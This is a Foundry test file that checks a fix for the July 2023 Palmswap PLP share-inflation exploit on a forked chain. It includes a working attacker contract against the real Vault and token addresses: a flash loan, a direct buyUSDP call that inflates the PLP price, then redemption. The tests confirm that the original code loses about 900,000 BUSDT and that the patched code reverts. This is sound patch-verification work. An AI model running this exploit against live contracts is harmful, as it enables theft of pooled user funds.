// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.10;

import "forge-std/Test.sol";

// Patch verification for the Palmswap (Jul 2023) PLP share-inflation exploit.
//
// The fix (patch/fix.diff): Vault._validateManager() no longer depends on the
// inManagerMode switch (off at the fork block). buyUSDP()/sellUSDP() accept only the
// PlpManager or a governance-registered manager, so a direct buyUSDP() can no longer
// raise poolAmount (and the PLP price) without minting PLP. The patched runtime in
// patch/runtime/<address>.hex is the patched source (patch/src/...) compiled with the
// on-chain implementation's exact compiler settings; it is built by crypto-training's
// scripts/build-poc-patch.mjs and is the same code the EVM Playground runs in
// "Patched" mode. It is etched over the Vault IMPLEMENTATION the proxy delegates to.
//
// Run offline: _shared/run_poc.sh 2023-07-Palmswap_exp -vv

interface IERC20P {
    function balanceOf(address) external view returns (uint256);
    function approve(address, uint256) external returns (bool);
    function transfer(address, uint256) external returns (bool);
    function totalSupply() external view returns (uint256);
}

interface IVaultP {
    function buyUSDP(address _receiver) external returns (uint256);
    function sellUSDP(address _receiver) external returns (uint256);
    function poolAmount() external view returns (uint256);
    function inManagerMode() external view returns (bool);
    function isManager(address) external view returns (bool);
}

interface ILiquidityEventP {
    function purchasePlp(uint256 _amountIn, uint256 _minUsdp, uint256 _minPlp) external returns (uint256 amountOut);
    function unstakeAndRedeemPlp(uint256 _plpAmount, uint256 _minOut, address _receiver) external returns (uint256);
}

interface IAaveFlashloanP {
    function flashLoan(
        address receiverAddress,
        address[] calldata assets,
        uint256[] calldata amounts,
        uint256[] calldata modes,
        address onBehalfOf,
        bytes calldata params,
        uint16 referralCode
    ) external;
}

IERC20P constant BUSDT = IERC20P(0x55d398326f99059fF775485246999027B3197955);
IERC20P constant PLP = IERC20P(0x8b47515579c39a31871D874a23Fb87517b975eCC);
IERC20P constant USDP = IERC20P(0x04C7c8476F91D2D6Da5CaDA3B3e17FC4532Fe0cc);
IVaultP constant VAULT = IVaultP(0x806f709558CDBBa39699FBf323C8fDA4e364Ac7A);
address constant VAULT_IMPL = 0xEA625E24a40B07F5094B390257f772580E757055;
ILiquidityEventP constant LIQUIDITY_EVENT = ILiquidityEventP(0xd990094A611c3De34664dd3664ebf979A1230FC1);
IAaveFlashloanP constant RADIANT = IAaveFlashloanP(0xd50Cf00b6e600Dd036Ba8eF475677d816d6c4281);
address constant PLP_MANAGER = 0x6876B9804719d8D9F5AEb6ad1322270458fA99E0;
address constant FPLP = 0x305496cecCe61491794a4c36D322b42Bb81da9c4;

/// The DeFiHackLabs attack from test/Palmswap_exp.sol (inline in the test there),
/// moved into its own contract so it can run against both versions. Same calls and
/// constants as the Playground's synthetic exploit (PalmswapDrain).
contract PalmswapAttacker {
    function run() external {
        BUSDT.approve(PLP_MANAGER, type(uint256).max);
        BUSDT.approve(address(RADIANT), type(uint256).max);
        PLP.approve(FPLP, type(uint256).max);

        address[] memory assets = new address[](1);
        assets[0] = address(BUSDT);
        uint256[] memory amounts = new uint256[](1);
        amounts[0] = 3_000_000 * 1e18;
        uint256[] memory modes = new uint256[](1);
        modes[0] = 0;
        RADIANT.flashLoan(address(this), assets, amounts, modes, address(this), bytes(""), 0);
    }

    function executeOperation(address[] calldata, uint256[] calldata, uint256[] calldata, address, bytes calldata)
        external
        returns (bool)
    {
        uint256 amountOut = LIQUIDITY_EVENT.purchasePlp(1_000_000 * 1e18, 0, 0);

        BUSDT.transfer(address(VAULT), 2_000_000 * 1e18);
        VAULT.buyUSDP(address(this));

        uint256 amountUSDP = LIQUIDITY_EVENT.unstakeAndRedeemPlp(amountOut - 13_294 * 1e15, 0, address(this));

        USDP.transfer(address(VAULT), amountUSDP - 3154 * 1e18);
        VAULT.sellUSDP(address(this));

        return true;
    }
}

contract PalmswapPatchTest is Test {
    string constant PATCHED_RUNTIME = "patch/runtime/0xea625e24a40b07f5094b390257f772580e757055.hex";

    function setUp() public {
        vm.createSelectFork("http://127.0.0.1:8546", 30_248_637);
        vm.label(address(BUSDT), "BUSDT");
        vm.label(address(PLP), "PLP");
        vm.label(address(USDP), "USDP");
        vm.label(address(VAULT), "Vault");
        vm.label(VAULT_IMPL, "VaultImpl");
        vm.label(address(LIQUIDITY_EVENT), "LiquidityEvent");
        vm.label(address(RADIANT), "RadiantLP");
        vm.label(PLP_MANAGER, "PlpManager");
        vm.label(FPLP, "fPLP");
    }

    function _applyPatch() internal {
        vm.etch(VAULT_IMPL, vm.parseBytes(vm.trim(vm.readFile(PATCHED_RUNTIME))));
    }

    /// Control: on the original code the attack drains ~901,456 BUSDT from the PLP backing.
    function test_vulnerable_exploitDrainsPlpPool() public {
        uint256 vaultBefore = BUSDT.balanceOf(address(VAULT));
        PalmswapAttacker attacker = new PalmswapAttacker();
        attacker.run();
        uint256 profit = BUSDT.balanceOf(address(attacker));
        emit log_named_decimal_uint("vulnerable: attacker BUSDT profit", profit, 18);
        emit log_named_decimal_uint("vulnerable: Vault BUSDT lost", vaultBefore - BUSDT.balanceOf(address(VAULT)), 18);
        assertGt(profit, 900_000 ether, "vulnerable Vault should be drained");
    }

    /// The patched Vault: the same attack reverts on the direct buyUSDP(); nothing moves.
    function test_patched_exploitBlocked() public {
        _applyPatch();
        // Fork-block configuration the fix must hold under: manager mode off, PlpManager not registered.
        assertFalse(VAULT.inManagerMode());
        assertFalse(VAULT.isManager(PLP_MANAGER));

        uint256 vaultBefore = BUSDT.balanceOf(address(VAULT));
        uint256 poolBefore = VAULT.poolAmount();
        uint256 plpSupplyBefore = PLP.totalSupply();

        PalmswapAttacker attacker = new PalmswapAttacker();
        vm.expectRevert(bytes("Vault: forbidden"));
        attacker.run();

        emit log_named_decimal_uint("patched: attacker BUSDT", BUSDT.balanceOf(address(attacker)), 18);
        emit log_named_decimal_uint("patched: Vault BUSDT before", vaultBefore, 18);
        emit log_named_decimal_uint("patched: Vault BUSDT after", BUSDT.balanceOf(address(VAULT)), 18);
        assertEq(BUSDT.balanceOf(address(attacker)), 0, "attacker must not profit");
        assertEq(BUSDT.balanceOf(address(VAULT)), vaultBefore, "Vault keeps its BUSDT");
        assertEq(VAULT.poolAmount(), poolBefore, "poolAmount unchanged");
        assertEq(PLP.totalSupply(), plpSupplyBefore, "PLP supply unchanged");
    }

    /// Direct calls to both AUM levers are refused for anyone but the PlpManager.
    function test_patched_directBuyAndSellUSDPRefused() public {
        _applyPatch();
        address eve = makeAddr("eve");
        deal(address(BUSDT), eve, 1_000 ether);
        vm.startPrank(eve);
        BUSDT.transfer(address(VAULT), 1_000 ether);
        vm.expectRevert(bytes("Vault: forbidden"));
        VAULT.buyUSDP(eve);
        vm.expectRevert(bytes("Vault: forbidden"));
        VAULT.sellUSDP(eve);
        vm.stopPrank();
    }

    /// The PLP flow still works on the patched Vault: an honest LP buys PLP and redeems it
    /// for about what it paid (minus the 0.30% mint and burn fees).
    function test_patched_purchaseAndRedeemPlpStillWork() public {
        _applyPatch();
        address alice = makeAddr("alice");
        uint256 deposit = 10_000 ether;
        deal(address(BUSDT), alice, deposit);

        uint256 poolBefore = VAULT.poolAmount();
        vm.startPrank(alice);
        BUSDT.approve(PLP_MANAGER, type(uint256).max);
        PLP.approve(FPLP, type(uint256).max);
        uint256 plpOut = LIQUIDITY_EVENT.purchasePlp(deposit, 0, 0);
        assertGt(plpOut, 0, "PLP minted");
        assertEq(VAULT.poolAmount(), poolBefore + deposit, "deposit counted into poolAmount");

        uint256 redeemPlp = plpOut / 2;
        uint256 got = LIQUIDITY_EVENT.unstakeAndRedeemPlp(redeemPlp, 0, alice);
        vm.stopPrank();

        emit log_named_decimal_uint("patched: PLP minted for 10,000 BUSDT", plpOut, 18);
        emit log_named_decimal_uint("patched: BUSDT back for half the PLP", got, 18);
        assertEq(BUSDT.balanceOf(alice), got, "redeemed BUSDT received");
        // Half the PLP returns half the deposit minus the two 0.30% fees (allow 1%).
        assertGt(got, (deposit / 2) * 99 / 100, "fair redemption");
        assertLe(got, deposit / 2, "no gain from a round trip");
    }
}
